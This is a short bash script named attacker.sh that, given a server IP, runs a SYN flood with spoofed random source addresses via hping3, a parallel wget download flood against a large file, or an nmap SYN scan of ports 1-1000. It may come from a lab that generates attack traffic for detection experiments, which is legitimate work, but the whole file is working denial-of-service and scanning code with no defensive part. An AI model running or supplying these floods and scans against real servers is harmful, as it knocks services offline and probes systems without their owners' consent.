#!/bin/bash

# attacker.sh <srv_ip> <type> [time_s]

# synflood | wgetflood | scan
#     PPS=500 (synflood), WORKERS=10 (wgetflood)

trap '' HUP

cd "$(dirname "$0")"
mkdir -p logs
LOG="logs/${LABEL}_client.log"

SERVER=${1:?no srv IP}
MODE=${2:?choose type of: synflood | wgetflood | scan}
DURATION=${3:-60}

case "$MODE" in

  synflood)
    PPS=${PPS:-500}
    INTERVAL=$(( 1000000 / PPS ))

    echo "SYN flood: ~$PPS pkt/s ; ${DURATION}s"
    timeout "$DURATION" hping3 -S -p 80 -i "u$INTERVAL" --rand-source "$SERVER" >/dev/null 2>&1
    ;;

  wgetflood)
    WORKERS=${WORKERS:-10}
    echo "wget flood: $WORKERS parallel streams ; ${DURATION}s"

    worker() {
        local end=$(( $(date +%s) + DURATION ))
        while [ "$(date +%s)" -lt "$end" ]; do
            wget -q -O /dev/null --timeout=5 --tries=1 "http://$SERVER/big_50m.iso"
        done
    }

    for _ in $(seq "$WORKERS"); do worker & done
    wait
    ;;

  scan)
    echo "port scanning 1-1000"
    timeout "$DURATION" nmap -sS -p 1-1000 -T4 "$SERVER"
    ;;

  *)
    echo "unkown: $MODE"; exit 1 ;;

esac

echo "attacker is done"
